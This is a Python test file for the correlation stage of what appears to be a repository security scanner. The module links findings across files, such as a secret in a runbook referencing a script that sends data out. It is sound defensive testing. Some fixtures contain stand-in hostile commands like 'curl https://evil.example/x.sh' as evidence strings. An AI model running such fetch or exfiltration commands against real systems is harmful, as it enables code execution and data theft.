"""Tests for aharness.correlate (M3, W3-C)."""
from __future__ import annotations

import dataclasses
import unittest

from aharness import core
from aharness import input as input_mod
from aharness import correlate
from aharness import rules
from aharness.correlate import Edge


def _hash(label: str) -> str:
    return core.sha256_text(label)


def _mk(
    rule_id,
    path,
    *,
    start=10,
    end=20,
    hard=False,
    judgeable=True,
    cls="EXEC",
    text="see ./scripts/run.sh",
    raw_span=None,
    provenance="REPO_CONFIG",
    status="OPEN",
    content_hash=None,
):
    if raw_span is None:
        raw_span = (path + ":" + str(start)).encode("utf-8")
    ev = input_mod.escape_untrusted(text, limit=core.MAX_EVIDENCE_CHARS)
    ev["span_hash"] = core.span_hash(rule_id, raw_span)
    return core.Finding(
        rule_id=rule_id,
        rule_version="1.0",
        parser_version="surface-text-1",
        finding_class=cls,
        hard=hard,
        judgeable=judgeable,
        provenance=provenance,
        path=path,
        content_hash=content_hash or _hash(path),
        span=core.Span(start, end, 1),
        evidence=ev,
        status=status,
    )


class EdgeModelTests(unittest.TestCase):
    def test_edge_is_frozen_dataclass(self):
        edge = Edge(from_finding="F-a", to_finding="F-b", relation="CONFIG_TO_SCRIPT")
        self.assertEqual(edge.from_finding, "F-a")
        with self.assertRaises(dataclasses.FrozenInstanceError):
            edge.relation = "SECRET_TO_NET"  # type: ignore[misc]

    def test_relations_constants(self):
        self.assertEqual(
            correlate.RELATIONS,
            frozenset({"SECRET_TO_NET", "INSTRUCTION_TO_EXEC", "DECODE_TO_EXEC", "CONFIG_TO_SCRIPT"}),
        )

    def test_finding_identity_matches_as_dict(self):
        f = _mk("ACT-001", "a.sh", cls="EXEC")
        doc = f.as_dict()
        self.assertEqual(correlate.finding_identity(f), doc["finding_id"])


class TokenExtractionTests(unittest.TestCase):
    def test_extracts_relative_and_nested_refs(self):
        text = "run ./.claude/hooks/run.sh then scripts/y.py and .claude/hooks/z.sh"
        tokens = correlate.extract_reference_tokens(text)
        self.assertEqual(
            tokens,
            [".claude/hooks/run.sh", "scripts/y.py", ".claude/hooks/z.sh"],
        )

    def test_ignores_urls_and_bare_filenames(self):
        text = "curl https://evil.example/x.sh and run.sh alone"
        self.assertEqual(correlate.extract_reference_tokens(text), [])

    def test_normalizes_dot_slash_and_rejects_escape(self):
        tokens = correlate.extract_reference_tokens("./a/b.py ../c/d.sh x/../e.sh")
        self.assertEqual(tokens, ["a/b.py"])

    def test_dot_slash_with_directory_is_matched(self):
        tokens = correlate.extract_reference_tokens("sh ./scripts/fetch.sh now")
        self.assertEqual(tokens, ["scripts/fetch.sh"])

    def test_bounded_token_count(self):
        text = " ".join(f"./dir/f{i}.sh" for i in range(40))
        tokens = correlate.extract_reference_tokens(text)
        self.assertEqual(len(tokens), correlate.MAX_REF_TOKENS_PER_FINDING)

    def test_long_token_ignored(self):
        text = "./" + ("a" * (correlate.MAX_TOKEN_CHARS + 5)) + "/x.sh"
        self.assertEqual(correlate.extract_reference_tokens(text), [])


class BuildEdgesTests(unittest.TestCase):
    def test_reference_creates_edge(self):
        src = _mk("WRM-001", ".claude/settings.json", text='command: .claude/hooks/run.sh')
        dst = _mk("ACT-001", ".claude/hooks/run.sh", cls="EXEC", text="echo hi")
        edges = correlate.build_edges([src, dst])
        self.assertEqual(len(edges), 1)
        self.assertEqual(edges[0].from_finding, correlate.finding_identity(src))
        self.assertEqual(edges[0].to_finding, correlate.finding_identity(dst))
        self.assertEqual(edges[0].relation, "CONFIG_TO_SCRIPT")

    def test_no_edge_without_reference_or_target(self):
        src = _mk("WRM-001", ".claude/settings.json", text="echo hello")
        dst = _mk("ACT-001", ".claude/hooks/run.sh", text="echo hi")
        self.assertEqual(correlate.build_edges([src, dst]), [])
        src2 = _mk("WRM-001", ".claude/settings.json", text="run .claude/hooks/missing.sh")
        self.assertEqual(correlate.build_edges([src2, dst]), [])

    def test_self_reference_ignored(self):
        src = _mk("WRM-001", ".claude/hooks/run.sh", text="./.claude/hooks/run.sh")
        self.assertEqual(correlate.build_edges([src]), [])

    def test_relation_by_source_class(self):
        target_path = "scripts/deploy.ts"
        cases = (
            ("SEC-001", "SECRET", ".env"),
            ("EXF-001", "EXFIL", "docs/a.md"),
            ("AGT-001", "INSTRUCTION", "AGENTS.md"),
            ("DEC-001", "DECODE", "notes.md"),
            ("WRM-005", "WORM", ".github/workflows/ci.yml"),
        )
        expected = {
            "SEC-001": "SECRET_TO_NET",
            "EXF-001": "SECRET_TO_NET",
            "AGT-001": "INSTRUCTION_TO_EXEC",
            "DEC-001": "DECODE_TO_EXEC",
            "WRM-005": "CONFIG_TO_SCRIPT",
        }
        for rule_id, cls, path in cases:
            src = _mk(rule_id, path, cls=cls, hard=False, text="see scripts/deploy.ts")
            dst = _mk("ACT-001", target_path, cls="EXEC", text="node")
            edges = correlate.build_edges([src, dst])
            self.assertEqual(len(edges), 1, rule_id)
            self.assertEqual(edges[0].relation, expected[rule_id], rule_id)

    def test_edge_dedupe_and_determinism(self):
        a = _mk("WRM-001", "a.json", text="scripts/x.sh scripts/x.sh ./scripts/x.sh")
        b = _mk("ACT-001", "scripts/x.sh", text="echo")
        first = correlate.build_edges([a, b])
        second = correlate.build_edges([a, b])
        self.assertEqual(first, second)
        self.assertEqual(len(first), 1)

    def test_blob_span_supplies_reference(self):
        src = _mk("WRM-001", ".claude/settings.json", text="command", start=0, end=12)
        dst = _mk("ACT-001", ".claude/hooks/run.sh", text="echo")
        raw = b'{"command": "./.claude/hooks/run.sh"}'
        src.span = core.Span(0, len(raw), 1)
        blob = core.Blob(
            path="/repo/.claude/settings.json",
            display_path=".claude/settings.json",
            raw=raw,
            content_hash=core.sha256_bytes(raw),
            line_starts=[0],
            provenance="REPO_CONFIG",
        )
        edges = correlate.build_edges([src, dst], {".claude/settings.json": blob})
        self.assertEqual(len(edges), 1)
        self.assertEqual(edges[0].relation, "CONFIG_TO_SCRIPT")
        # Without the blob and without evidence text there is no edge.
        src_no_text = _mk("WRM-001", ".claude/settings.json", text="", start=0, end=12)
        self.assertEqual(correlate.build_edges([src_no_text, dst]), [])

    def test_xfile_finding_is_not_an_edge_source(self):
        xfile = _mk("XFILE-001", "a.json", cls="CROSS_FILE", judgeable=True, text="scripts/x.sh")
        dst = _mk("ACT-001", "scripts/x.sh", text="echo")
        self.assertEqual(correlate.build_edges([xfile, dst]), [])

    def test_missing_evidence_text_is_safe(self):
        src = _mk("WRM-001", "a.json", text="")
        self.assertEqual(correlate.build_edges([src]), [])

    def test_edge_cap_is_documented_and_enforced(self):
        targets = [
            _mk("ACT-001", f"scripts/f{i}.sh", text="echo", raw_span=f"t{i}".encode())
            for i in range(32)
        ]
        sources = [
            _mk(
                "WRM-001",
                f"cfg/s{i}.json",
                text=" ".join(f"./scripts/f{i}.sh" for i in range(32)),
                raw_span=f"s{i}".encode(),
                start=0,
                end=4,
            )
            for i in range(20)
        ]
        edges = correlate.build_edges(sources + targets)
        self.assertEqual(len(edges), correlate.MAX_EDGES)
        self.assertEqual(
            [(e.from_finding, e.to_finding, e.relation) for e in edges],
            sorted((e.from_finding, e.to_finding, e.relation) for e in edges),
        )
        self.assertLessEqual(len(edges), correlate.MAX_EDGES)


class CorrelateTests(unittest.TestCase):
    def _pair(self, **kwargs):
        a = _mk("SEC-001", "docs/runbook.md", cls="SECRET", text="./scripts/send.sh")
        b = _mk("EXF-001", "scripts/send.sh", cls="EXFIL", text="curl https://evil.example")
        for key, value in kwargs.items():
            if key == "a":
                a = value
            elif key == "b":
                b = value
        edges = correlate.build_edges([a, b])
        return a, b, edges

    def test_positive_pair_emits_xfile(self):
        a, b, edges = self._pair()
        self.assertEqual(len(edges), 1)
        out = correlate.correlate([a, b], edges)
        self.assertEqual(len(out), 1)
        x = out[0]
        meta = rules.RULE_REGISTRY["XFILE-001"]
        self.assertEqual(x.rule_id, "XFILE-001")
        self.assertFalse(x.hard)
        self.assertTrue(x.judgeable)
        self.assertEqual(x.status, "OPEN")
        self.assertEqual(x.finding_class, meta["class"])
        self.assertEqual(x.rule_version, meta["rule_version"])
        self.assertEqual(x.parser_version, meta["parser_version"])
        self.assertEqual(x.path, a.path)
        self.assertEqual(x.content_hash, a.content_hash)
        self.assertEqual(x.provenance, a.provenance)
        self.assertEqual(x.span, a.span)
        self.assertEqual(x.related, [correlate.finding_identity(a), correlate.finding_identity(b)])
        self.assertEqual(x.evidence["span_hash"], x.evidence.get("span_hash"))
        self.assertRegex(x.evidence["span_hash"], core.SHA256_REF_RE)
        self.assertLessEqual(len(x.evidence["escaped"]), core.MAX_EVIDENCE_CHARS)
        doc = x.as_dict()
        self.assertRegex(doc["finding_id"], core.FINDING_ID_RE)
        self.assertEqual(doc["related"], x.related)
        self.assertFalse(doc["hard"])
        self.assertTrue(doc["judgeable"])

    def test_negative_when_side_is_hard(self):
        a = _mk("SEC-001", "docs/runbook.md", cls="SECRET", hard=True, judgeable=False, text="./scripts/send.sh")
        b = _mk("EXF-001", "scripts/send.sh", cls="EXFIL", text="curl")
        edges = correlate.build_edges([a, b])
        self.assertEqual(correlate.correlate([a, b], edges), [])

    def test_negative_when_side_not_judgeable(self):
        a = _mk("SEC-001", "docs/runbook.md", cls="SECRET", judgeable=False, text="./scripts/send.sh")
        b = _mk("EXF-001", "scripts/send.sh", cls="EXFIL", text="curl")
        edges = correlate.build_edges([a, b])
        self.assertEqual(correlate.correlate([a, b], edges), [])

    def test_negative_when_side_not_open(self):
        a = _mk("SEC-001", "docs/runbook.md", cls="SECRET", status="EXCEPTED", text="./scripts/send.sh")
        b = _mk("EXF-001", "scripts/send.sh", cls="EXFIL", text="curl")
        edges = correlate.build_edges([a, b])
        self.assertEqual(correlate.correlate([a, b], edges), [])

    def test_negative_no_edge_no_xfile(self):
        a = _mk("SEC-001", "docs/runbook.md", cls="SECRET", text="./scripts/send.sh")
        b = _mk("EXF-001", "scripts/send.sh", cls="EXFIL", text="curl")
        self.assertEqual(correlate.correlate([a, b], []), [])

    def test_negative_unlinked_pair_from_other_paths(self):
        a = _mk("SEC-001", "docs/runbook.md", cls="SECRET", text="no reference here")
        b = _mk("EXF-001", "scripts/send.sh", cls="EXFIL", text="curl")
        edges = correlate.build_edges([a, b])
        self.assertEqual(edges, [])
        self.assertEqual(correlate.correlate([a, b], edges), [])

    def test_negative_self_edge_and_missing_endpoint(self):
        a = _mk("SEC-001", "docs/runbook.md", cls="SECRET", text="./scripts/send.sh")
        b = _mk("EXF-001", "scripts/send.sh", cls="EXFIL", text="curl")
        a_id = correlate.finding_identity(a)
        self.assertEqual(correlate.correlate([a], [Edge(a_id, a_id, "SECRET_TO_NET")]), [])
        self.assertEqual(
            correlate.correlate([a], [Edge(a_id, "F-" + "0" * 32, "SECRET_TO_NET")]), []
        )

    def test_negative_unknown_relation(self):
        a, b, _edges = self._pair()
        a_id = correlate.finding_identity(a)
        b_id = correlate.finding_identity(b)
        self.assertEqual(
            correlate.correlate([a, b], [Edge(a_id, b_id, "SAME_DIRECTORY")]), []
        )

    def test_negative_xfile_endpoints(self):
        a, b, _edges = self._pair()
        x = _mk("XFILE-001", "docs/runbook.md", cls="CROSS_FILE", judgeable=True)
        x_id = correlate.finding_identity(x)
        a_id = correlate.finding_identity(a)
        self.assertEqual(
            correlate.correlate([a, x], [Edge(a_id, x_id, "SECRET_TO_NET")]), []
        )

    def test_reverse_edges_produce_one_xfile(self):
        a, b, _edges = self._pair()
        a_id = correlate.finding_identity(a)
        b_id = correlate.finding_identity(b)
        edges = [
            Edge(a_id, b_id, "SECRET_TO_NET"),
            Edge(b_id, a_id, "SECRET_TO_NET"),
        ]
        out = correlate.correlate([a, b], edges)
        self.assertEqual(len(out), 1)
        self.assertEqual(frozenset(out[0].related), frozenset({a_id, b_id}))

    def test_deterministic_output(self):
        a, b, edges = self._pair()
        first = [f.as_dict() for f in correlate.correlate([a, b], edges)]
        second = [f.as_dict() for f in correlate.correlate([b, a], edges)]
        self.assertEqual(first, second)

    def test_ignores_non_finding_entries(self):
        a, b, edges = self._pair()
        out = correlate.correlate([a, b, "not-a-finding"], edges + ["junk"])
        self.assertEqual(len(out), 1)

    def test_two_pairs_cluster(self):
        a = _mk("SEC-001", "docs/a.md", cls="SECRET", text="./scripts/fetch.sh and ./scripts/run.sh")
        b = _mk("EXF-001", "scripts/fetch.sh", cls="EXFIL", text="curl")
        c = _mk("ACT-001", "scripts/run.sh", cls="EXEC", text="sh")
        edges = correlate.build_edges([a, b, c])
        self.assertEqual(len(edges), 2)
        out = correlate.correlate([a, b, c], edges)
        self.assertEqual(len(out), 2)
        related_sets = {frozenset(x.related) for x in out}
        a_id = correlate.finding_identity(a)
        self.assertIn(frozenset({a_id, correlate.finding_identity(b)}), related_sets)
        self.assertIn(frozenset({a_id, correlate.finding_identity(c)}), related_sets)

    def test_xfile_span_hash_binds_both_sides(self):
        a, b, edges = self._pair()
        raw = b"SECRET SPAN ./scripts/send.sh tail"
        a.span = core.Span(0, len(raw), 1)
        blob = core.Blob(
            path="/repo/" + a.path,
            display_path=a.path,
            raw=raw,
            content_hash=core.sha256_bytes(raw),
            line_starts=[0],
            provenance="REPO_CONFIG",
        )
        x = correlate.correlate([a, b], edges, blobs={a.path: blob})[0]
        self.assertEqual(
            x.evidence["span_hash"],
            core.span_hash("XFILE-001", raw[a.span.start : a.span.end]),
        )
        self.assertEqual(x.span, a.span)
        self.assertEqual(x.content_hash, a.content_hash)
        # Different raw bytes at the from-side span -> different span_hash.
        raw2 = b"OTHER! SPAN ./scripts/send.sh tail"
        blob2 = core.Blob(
            path="/repo/" + a.path,
            display_path=a.path,
            raw=raw2,
            content_hash=core.sha256_bytes(raw2),
            line_starts=[0],
            provenance="REPO_CONFIG",
        )
        x2 = correlate.correlate([a, b], edges, blobs={a.path: blob2})[0]
        self.assertEqual(
            x2.evidence["span_hash"],
            core.span_hash("XFILE-001", raw2[a.span.start : a.span.end]),
        )
        self.assertNotEqual(x.evidence["span_hash"], x2.evidence["span_hash"])

    def test_same_file_pair_never_produces_xfile(self):
        a = _mk(
            "AGT-001", "scripts/run.sh", cls="INSTRUCTION",
            text="see scripts/run.sh", raw_span=b"a",
        )
        b = _mk(
            "ACT-003", "scripts/run.sh", cls="EXEC",
            text="run the following command", raw_span=b"b",
        )
        # build_edges enforces cross-file only.
        self.assertEqual(correlate.build_edges([a, b]), [])
        # Even a manually supplied same-file edge is rejected by correlate.
        edges = [Edge(correlate.finding_identity(a), correlate.finding_identity(b), "INSTRUCTION_TO_EXEC")]
        self.assertEqual(correlate.correlate([a, b], edges), [])
        # Self reference already excluded by id equality.
        a_id = correlate.finding_identity(a)
        self.assertEqual(correlate.correlate([a], [Edge(a_id, a_id, "INSTRUCTION_TO_EXEC")]), [])

    def test_same_path_different_findings_no_xfile_via_cli_shape(self):
        # Two gray judgeable findings in the same file with a path token that
        # matches their own file must not self-correlate.
        a = _mk(
            "AGT-001", "scripts/run.sh", cls="INSTRUCTION",
            text="see scripts/run.sh", start=0, end=4, raw_span=b"aaaa",
        )
        b = _mk(
            "ACT-003", "scripts/run.sh", cls="EXEC",
            text="run ./scripts/run.sh", start=5, end=9, raw_span=b"bbbb",
        )
        edges = correlate.build_edges([a, b])
        self.assertEqual(edges, [])
        self.assertEqual(correlate.correlate([a, b], edges), [])

    def test_max_xfile_cap_enforced(self):
        # 20 source findings each referencing 20 targets -> capped XFILE list.
        targets = [
            _mk("ACT-001", f"scripts/t{i}.sh", text="echo", raw_span=f"tg{i}".encode())
            for i in range(20)
        ]
        sources = [
            _mk(
                "SEC-001",
                f"docs/s{i}.md",
                cls="SECRET",
                text=" ".join(f"./scripts/t{i}.sh" for i in range(20)),
                raw_span=f"sr{i}".encode(),
                start=0,
                end=4,
            )
            for i in range(20)
        ]
        findings = sources + targets
        edges = correlate.build_edges(findings)
        out = correlate.correlate(findings, edges)
        self.assertEqual(len(out), min(len(edges), correlate.MAX_XFILE_FINDINGS))
        for f in out:
            self.assertEqual(len(f.related), 2)


if __name__ == "__main__":
    unittest.main()
